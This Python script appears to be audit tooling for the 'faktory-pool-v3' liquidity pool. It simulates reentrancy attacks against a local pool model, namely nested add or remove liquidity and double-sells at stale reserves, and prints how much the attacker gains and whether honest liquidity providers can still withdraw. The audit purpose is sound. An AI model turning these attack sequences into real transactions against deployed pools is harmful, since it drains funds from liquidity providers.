#!/usr/bin/env python3
"""Concrete traces for faktory-pool-v3 audit. Exact integer arithmetic."""
from model import Pool
from fractions import Fraction

def show(label, pool):
    print(f"{label}: Rs={pool.Rs:,} Rt={pool.Rt:,} S={pool.S:,} "
          f"Bs={pool.Bs:,} Bt={pool.Bt:,} a_s={pool.a_s:,} a_t={pool.a_t:,} "
          f"a_lp={pool.a_lp:,} fees={pool.fees:,}")

print("=" * 78)
print("TRACE A: nested add-liquidity (pool actor) inside remove-liquidity")
print("token payout. add/remove-liquidity have NO gate check, so this works")
print("with gated=true. Reserves/supply inflated phantom; balances unmoved.")
print("=" * 78)
# Rs=Rt=S=10M, attacker holds 5M LP (half), seed/other LPs hold 5M
base = Pool(10_000_000, 10_000_000, 10_000_000, 0, 0, 5_000_000)
show("init        ", base)
p = base.clone()
ok = p.outer_with_nested("remove", 2_500_000, "add", 5_000_000)
print("outer remove(2.5M) + nested add(5M) ok:", ok)
show("after tx    ", p)
print(f"reserve/balance drift: Rs-Bs={p.Rs-p.Bs:,} Rt-Bt={p.Rt-p.Bt:,}")
ok = p.remove(p.a_lp)
print("attacker redeems remaining LP ok:", ok)
show("after redeem", p)
print(f"attacker total out: sBTC={p.a_s:,} token={p.a_t:,} "
      f"(initial LP claim was 5,000,000 / 5,000,000)")
print(f"remaining LP supply={p.S:,} (incl. pool-held phantom LP), "
      f"reserves Rs={p.Rs:,} vs balance Bs={p.Bs:,}")
# can remaining honest LP (say 2.5M of the 5M non-attacker, rest locked seed) exit?
q = p.clone(); q.a_lp = 2_500_000
print("honest LP remove(2.5M) quote:", q.quote_remove(2_500_000),
      "balances Bs/Bt:", q.Bs, q.Bt, "-> ok:", q.remove(2_500_000))
show("after honest", q)

print()
print("=" * 78)
print("TRACE A2: same nested-add inside BUY token payout (gated=true)")
print("=" * 78)
base = Pool(10_000_000, 10_000_000, 10_000_000, 20_000_000, 0, 5_000_000)
show("init        ", base)
p = base.clone()
ok = p.outer_with_nested("buy", 100_000, "add", 5_000_000)
print("outer buy(100k) + nested add(5M) ok:", ok)
show("after tx    ", p)
print(f"drift Rs-Bs={p.Rs-p.Bs:,} Rt-Bt={p.Rt-p.Bt:,}")
ok = p.remove(p.a_lp)
print("attacker redeems all LP ok:", ok)
show("after redeem", p)
print(f"attacker sBTC={p.a_s:,} (started 20,000,000 + 5M LP claim), token={p.a_t:,}")

print()
print("=" * 78)
print("TRACE B: double-sell stale reserve. Outer sell X; nested sell X during")
print("token pull (reserves not yet booked). Compare sequential.")
print("=" * 78)
Rs, Rt, S = 1_000_000, 1_000_000_000_000, 1_000_000
X = 500_000_000_000
base = Pool(Rs, Rt, S, 0, 2 * X, 0)
p = base.clone()
ok = p.outer_with_nested("sell", X, "sell", X)
print(f"nested double-sell ok={ok} sBTC received={p.a_s:,} fees={p.fees:,}")
show("after nested", p)
q = base.clone(); q.sell(X); q.sell(X)
print(f"sequential sell X,X sBTC received={q.a_s:,} fees={q.fees:,}")
r = base.clone(); r.sell(2 * X)
print(f"single sell 2X     sBTC received={r.a_s:,} fees={r.fees:,}")
print(f"nested edge vs sequential: +{p.a_s - q.a_s:,} sats "
      f"({(p.a_s-q.a_s)/q.a_s*100:.1f}% more sBTC for same tokens)")

print()
print("=" * 78)
print("TRACE C: nested remove (ungated) during sell pull: exit LP at stale")
print("pre-sell price while own sell is pending. gated=true OK.")
print("=" * 78)
base = Pool(Rs, Rt, S, 0, X, 500_000)
p = base.clone()
ok = p.outer_with_nested("sell", X, "remove", 500_000)
print(f"sell+ nested remove ok={ok}"); show("after nested", p)
q = base.clone(); q.sell(X); q.remove(500_000)
print("sequential sell->remove:"); show("after seq   ", q)
r = base.clone(); r.remove(500_000); r.sell(X)
print("sequential remove->sell:"); show("after seq2  ", r)
print(f"nested sBTC={p.a_s:,} token={p.a_t:,}; seq1 sBTC={q.a_s:,} token={q.a_t:,}; "
      f"seq2 sBTC={r.a_s:,} token={r.a_t:,}")

print()
print("=" * 78)
print("TRACE D: nested remove (ungated) during add-liquidity token pull")
print("=" * 78)
base = Pool(Rs, Rt, S, 2_000_000, 2_000_000_000_000, 500_000)
p = base.clone()
ok = p.outer_with_nested("add", 500_000, "remove", 500_000)
print(f"add+ nested remove ok={ok}"); show("after nested", p)
q = base.clone(); q.add(500_000); q.remove(500_000)
print("sequential add->remove:"); show("after seq   ", q)
